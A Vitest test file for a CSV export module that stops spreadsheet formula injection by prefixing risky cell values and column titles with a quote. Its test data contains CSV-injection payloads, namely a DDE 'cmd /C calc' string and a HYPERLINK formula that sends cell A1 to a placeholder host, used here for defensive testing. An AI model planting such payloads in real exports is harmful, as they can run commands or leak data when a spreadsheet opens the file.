// @vitest-environment jsdom
/***********************************************************************
 *          csv_safe.test.js
 *
 *      The CSV of a card (csv_safe.js): a value that starts like a
 *      formula reaches a spreadsheet as text, a number stays a number,
 *      and the file a REAL Tabulator in jsdom hands over is neutralised
 *      in its cells and in its column titles (the columns of a card are
 *      the keys of its records). The last test reads the source of this
 *      yuno: no view may go back to Tabulator's own "csv".
 *
 *          Copyright (c) 2026, ArtGins.
 *          All Rights Reserved.
 ***********************************************************************/
import {describe, test, expect, afterEach} from "vitest";
import fs from "fs";
import path from "path";

globalThis.ResizeObserver = class {
    observe() {
    }
    unobserve() {
    }
    disconnect() {
    }
};

const {TabulatorFull: Tabulator} = await import("tabulator-tables");
const {csv_safe_text, csv_field, yui_csv_downloader} = await import("./csv_safe.js");

let tables = [];

afterEach(() => {
    for(let table of tables) {
        table.destroy();
    }
    tables = [];
    document.body.replaceChildren();
});

async function build_table(columns, data)
{
    let $div = document.createElement("div");
    document.body.appendChild($div);
    let table = new Tabulator($div, {columns: columns, data: data});
    tables.push(table);
    await new Promise((resolve) => table.on("tableBuilt", resolve));
    return table;
}

/*  The file a download would save, as text: the 5th argument of
 *  download() takes it in place of the browser.  */
function csv_of(table, downloader)
{
    let out = null;
    table.download(downloader, "x.csv", {}, "active", (data) => {
        out = data;
    });
    return out;
}

describe("csv_safe_text", () => {
    test("a text that starts like a formula gets a quote in front", () => {
        expect(csv_safe_text("=1+1")).toBe("'=1+1");
        expect(csv_safe_text("=HYPERLINK(\"http://x/?\"&A1,\"ok\")")).toBe("'=HYPERLINK(\"http://x/?\"&A1,\"ok\")");
        expect(csv_safe_text("+cmd|' /C calc'!A0")).toBe("'+cmd|' /C calc'!A0");
        expect(csv_safe_text("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0");
        expect(csv_safe_text("@SUM(1+1)")).toBe("'@SUM(1+1)");
        expect(csv_safe_text("\t=1+1")).toBe("'\t=1+1");
        expect(csv_safe_text("\r=1+1")).toBe("'\r=1+1");
        expect(csv_safe_text("\n=1+1")).toBe("'\n=1+1");
        /*  An importer that drops the blanks would see the formula  */
        expect(csv_safe_text("  =1+1")).toBe("'  =1+1");
        /*  Not a number: an operation  */
        expect(csv_safe_text("-1-1")).toBe("'-1-1");
        expect(csv_safe_text("+34 600 123 456")).toBe("'+34 600 123 456");
        expect(csv_safe_text("-pending")).toBe("'-pending");
    });

    test("a plain number written as text is left as it is", () => {
        for(let text of ["-5", "+5", "-5.25", "-.5", "+3.", "-1e3", "-1.5E-7", " -5 "]) {
            expect(csv_safe_text(text)).toBe(text);
        }
    });

    test("what cannot be a formula is not touched", () => {
        expect(csv_safe_text("abc")).toBe("abc");
        expect(csv_safe_text("a=b")).toBe("a=b");
        expect(csv_safe_text("user@host")).toBe("user@host");
        expect(csv_safe_text("2026-12-05")).toBe("2026-12-05");
        expect(csv_safe_text("'quoted")).toBe("'quoted");
        expect(csv_safe_text("")).toBe("");
        expect(csv_safe_text(-5)).toBe("-5");
        expect(csv_safe_text(-1.5e-7)).toBe("-1.5e-7");
        expect(csv_safe_text(true)).toBe("true");
        expect(csv_safe_text(null)).toBe("");
        expect(csv_safe_text(undefined)).toBe("");
        expect(csv_safe_text({a: "=1+1"})).toBe('{"a":"=1+1"}');
        expect(csv_safe_text(["=1+1"])).toBe('["=1+1"]');
    });

    test("a field is quoted, its quotes doubled, after the quote in front", () => {
        expect(csv_field('=A1&"x"')).toBe('"\'=A1&""x"""');
        expect(csv_field('say "hi", twice')).toBe('"say ""hi"", twice"');
        expect(csv_field(-5)).toBe('"-5"');
    });
});

describe("yui_csv_downloader on a real Tabulator", () => {
    const COLUMNS = [
        {title: "id", field: "id"},
        {title: "=cmd|' /C calc'!A0", field: "evil"},
        {title: "value", field: "value"},
        {title: "hidden", field: "hidden", visible: false},
        {title: "obj", field: "obj"}
    ];
    const DATA = [
        {id: "n1", evil: "=HYPERLINK(\"http://x/?\"&A1,\"ok\")", value: -5, hidden: "=h", obj: {k: "=1"}},
        {id: "-n2", evil: "@SUM(1)", value: "-7.5", hidden: "=h", obj: null},
        {id: "n3", evil: "plain, with \"quotes\"", value: "+cmd|x!A0", hidden: "=h", obj: [1]}
    ];

    test("no cell and no title of the file starts a formula", async () => {
        let table = await build_table(COLUMNS, DATA);
        let csv = csv_of(table, yui_csv_downloader);

        expect(csv.split("\n")).toEqual([
            '"id","\'=cmd|\' /C calc\'!A0","value","obj"',
            '"n1","\'=HYPERLINK(""http://x/?""&A1,""ok"")","-5","{""k"":""=1""}"',
            '"\'-n2","\'@SUM(1)","-7.5",""',
            '"n3","plain, with ""quotes""","\'+cmd|x!A0","[1]"'
        ]);
        for(let line of csv.split("\n")) {
            for(let field of line.split('","')) {
                expect(field.replace(/^"/, "")).not.toMatch(/^[=+@]/);
            }
        }
    });

    test("data with nothing to neutralise: the same bytes as Tabulator's own csv", async () => {
        let data = [
            {id: "n1", evil: "a \"b\"", value: -5, hidden: "h", obj: {k: 1}},
            {id: "n2", evil: "", value: "-7.5", hidden: "h", obj: null},
            {id: "n3", value: 0, obj: [1, "x"]}
        ];
        let columns = COLUMNS.map((c) => ({...c, title: c.field}));
        let table = await build_table(columns, data);
        expect(csv_of(table, yui_csv_downloader)).toBe(csv_of(table, "csv"));
        expect(csv_of(table, yui_csv_downloader).split("\n").length).toBe(4);
    });

    test("the delimiter and the bom of the options are kept", async () => {
        let table = await build_table([{title: "a", field: "a"}, {title: "b", field: "b"}], [{a: 1, b: "=x"}]);
        let out = null;
        table.download(yui_csv_downloader, "x.csv", {delimiter: ";", bom: true}, "active", (data) => {
            out = data;
        });
        expect(out).toBe('﻿"a";"b"\n"1";"\'=x"');
    });
});

describe("the views that export", () => {
    test("no view of this yuno downloads with Tabulator's own csv", () => {
        const dir = path.dirname(new URL(import.meta.url).pathname);
        let found = [];
        for(let name of fs.readdirSync(dir)) {
            if(!name.endsWith(".js") || name.endsWith(".test.js")) {
                continue;
            }
            let source = fs.readFileSync(path.join(dir, name), "utf8");
            if(/\.download(ToTab)?\(\s*["'`]/.test(source)) {
                found.push(name);
            }
        }
        expect(found).toEqual([]);
    });
});
